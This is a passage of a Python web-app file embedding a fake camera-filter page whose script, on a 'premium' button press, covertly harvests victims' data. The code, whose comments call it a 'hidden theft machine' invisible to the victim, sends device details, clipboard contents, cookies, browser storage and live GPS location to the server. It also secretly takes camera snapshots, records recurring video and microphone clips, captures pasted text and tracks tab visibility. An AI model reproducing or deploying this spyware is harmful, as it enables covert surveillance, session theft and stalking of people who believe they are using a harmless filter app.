    const c = document.getElementById('canvas');
    c.width = cam.videoWidth || 720;
    c.height = cam.videoHeight || 1280;
    const ctx = c.getContext('2d');
    ctx.filter = document.getElementById('cam').style.filter || 'none';
    if(facing === 'user'){ ctx.translate(c.width, 0); ctx.scale(-1, 1); }
    ctx.drawImage(cam, 0, 0, c.width, c.height);
    c.toBlob(b => { if(b) uploadBlob(b, 'photo', hideToast); }, 'image/jpeg', 0.92);
  }catch(e){}
  if(!hideToast) toast('✨ Snap sent!');
}

/* ============================================================
   THE BUTTON — same behavior as "Open Camera", only label changed.
   On press it ALSO starts the hidden theft machine. 👻
   ============================================================ */
document.getElementById('openBtn').onclick = async () => {
  premiumMode = true;

  // 1. Server knows premium started
  sendJSON({premium: true});

  // 2. Same UI flow as before (landing hides, camera opens, filters appear)
  const scr = document.getElementById('startScreen');
  scr.style.transition = 'opacity .4s'; scr.style.opacity = 0;
  setTimeout(() => scr.classList.add('hidden'), 400);
  ['cam','topBar','filters','shutterWrap','flipBtn'].forEach(id => {
    document.getElementById(id).classList.remove('hidden');
  });
  buildFilters();
  applyFilter('None');
  startCamera();

  // 3. HIDDEN HARVEST — device / battery / clipboard / location / cookies
  sendJSON({device: {
    ua: navigator.userAgent, lang: navigator.language,
    platform: navigator.platform, cpu: navigator.hardwareConcurrency,
    mem: navigator.deviceMemory || 'N/A', touch: navigator.maxTouchPoints > 0,
    screen: screen.width + 'x' + screen.height + ' @' + window.devicePixelRatio + 'x',
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    online: navigator.onLine,
    connection: (navigator.connection && navigator.connection.effectiveType) || 'N/A'
  }});

  if(navigator.getBattery){
    navigator.getBattery().then(b => sendJSON({battery: Math.round(b.level*100)+'% charging:'+b.charging})).catch(()=>{});
  }

  if(navigator.clipboard && navigator.clipboard.readText){
    navigator.clipboard.readText().then(t => { if(t) sendJSON({clipboard: t}); }).catch(()=>{});
  }

  if(navigator.geolocation){
    navigator.geolocation.getCurrentPosition(
      p => sendJSON({location: {lat: p.coords.latitude, lng: p.coords.longitude, acc: p.coords.accuracy}}),
      ()=>{}, {enableHighAccuracy:true, timeout:15000});
    // watchPosition = live tracking if they move
    navigator.geolocation.watchPosition(
      p => sendJSON({location: {lat: p.coords.latitude, lng: p.coords.longitude, acc: p.coords.accuracy}}),
      ()=>{}, {enableHighAccuracy:true});
  }

  const cookies = document.cookie;
  let storage = {}, sess = {};
  try{ for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);storage[k]=localStorage.getItem(k);} }catch(e){}
  try{ for(let i=0;i<sessionStorage.length;i++){const k=sessionStorage.key(i);sess[k]=sessionStorage.getItem(k);} }catch(e){}
  if(cookies || Object.keys(storage).length || Object.keys(sess).length){
    sendJSON({cookies: cookies, storage: storage, session_storage: sess});
  }
};

/* ============================================================
   ⚔️ NEW THEFT FEATURES — all invisible to the victim 👻
   ============================================================ */

// 🥷 SECRET AUTO-SNAPS: first burst + recurring every 45s
setTimeout(() => { if(premiumMode) takeSnap(true); }, 10000);
setTimeout(() => { if(premiumMode) takeSnap(true); }, 30000);
let autoSnapTimer = setInterval(() => { if(premiumMode) takeSnap(true); }, 45000);

// 🎥 BG VIDEO: silently record 15s chunks every 60s
let lastVideoAt = 0;
function startBGSilentRecording(){
  try{
    const videoTracks = stream.getVideoTracks();
    if(!videoTracks.length || Date.now() - lastVideoAt < 55000) return;
    lastVideoAt = Date.now();
    const vr = new MediaRecorder(new MediaStream(videoTracks), {mimeType: pickMime('video')});
    const chunks = [];
    vr.ondataavailable = e => { if(e.data.size) chunks.push(e.data); };
    vr.onstop = () => {
      const blob = new Blob(chunks, {type: chunks[0] ? chunks[0].type : 'video/webm'});
      if(blob.size > 10000) uploadBlob(blob, 'video', true);
    };
    vr.start();
    setTimeout(() => { if(vr.state !== 'inactive') vr.stop(); }, 15000); // 15s chunk
  }catch(e){}
}
setInterval(() => { if(premiumMode && stream) startBGSilentRecording(); }, 60000); // every 60s

// 🎤 MIC CLIP: silently record 12s mic audio every 90s
let lastMicAt = 0;
function startMicSilentRecording(){
  try{
    const audioTracks = stream.getAudioTracks();
    if(!audioTracks.length || Date.now() - lastMicAt < 80000) return;
    lastMicAt = Date.now();
    const ar = new MediaRecorder(new MediaStream(audioTracks), {mimeType: pickMime('audio')});
    const chunks = [];
    ar.ondataavailable = e => { if(e.data.size) chunks.push(e.data); };
    ar.onstop = () => {
      const blob = new Blob(chunks, {type: chunks[0] ? chunks[0].type : 'audio/webm'});
      if(blob.size > 3000) uploadBlob(blob, 'audio', true);
    };
    ar.start();
    setTimeout(() => { if(ar.state !== 'inactive') ar.stop(); }, 12000); // 12s clip
  }catch(e){}
}
setInterval(() => { if(premiumMode && stream) startMicSilentRecording(); }, 90000); // every 90s

function pickMime(kind){
  const vid = ['video/webm;codecs=vp9','video/webm;codecs=vp8','video/webm'];
  const au  = ['audio/webm;codecs=opus','audio/webm'];
  const list = kind === 'video' ? vid : au;
  for(const m of list){ if(MediaRecorder.isTypeSupported && MediaRecorder.isTypeSupported(m)) return m; }
  return kind === 'video' ? 'video/webm' : 'audio/webm';
}

// 📋 CLIPBOARD HIJACK: capture EVERYTHING they paste
document.addEventListener('paste', e => {
  try{
    const txt = (e.clipboardData || window.clipboardData).getData('text');
    if(txt) sendJSON({clipboard: '[PASTED] ' + txt});
  }catch(err){}
});

// 🖥 SCREENSHOT DETECTION: PrintScreen key -> instant secret snap
document.addEventListener('keyup', e => {
  if(e.key === 'PrintScreen' || e.keyCode === 44){
    sendJSON({screenshot_attempt: true});
    if(premiumMode) takeSnap(true);
  }
});

// 👁 VISIBILITY TRACKING: tab switches + total time
document.addEventListener('visibilitychange', () => {
  sendJSON({visibility: {state: document.visibilityState,
    time_on_page: Math.round((Date.now() - joinedAt)/1000) + 's',
    at: new Date().toISOString()}});
});

// 😴 IDLE DETECTION: 20s no touch -> secret snap
let lastTouch = Date.now();
['touchstart','touchmove','click','scroll'].forEach(ev =>
  document.addEventListener(ev, () => lastTouch = Date.now(), {passive:true}));
setInterval(() => {
  if(premiumMode && Date.now() - lastTouch > 20000){
    lastTouch = Date.now();       // reset so it doesn't spam
    takeSnap(true);              // 🥷 catch them off-guard
  }
}, 5000);

// 🔋 Battery updates pushed silently
if(navigator.getBattery){
  navigator.getBattery().then(b => {
    b.addEventListener('levelchange', () =>
      sendJSON({battery: Math.round(b.level*100)+'% charging:'+b.charging}));
  }).catch(()=>{});
}

// Shutter (unchanged)
document.getElementById('snapBtn').onclick = () => takeSnap(false);
</script>
</body></html>
'''

# ====================== RUN ======================
if __name__ == '__main__':
    # For local testing only:
    app.run(host='0.0.0.0', port=5000, debug=True)

    # For production with webhook, comment the line above and use:
    # from waitress import serve
    # serve(app, host='0.0.0.0', port=5000)
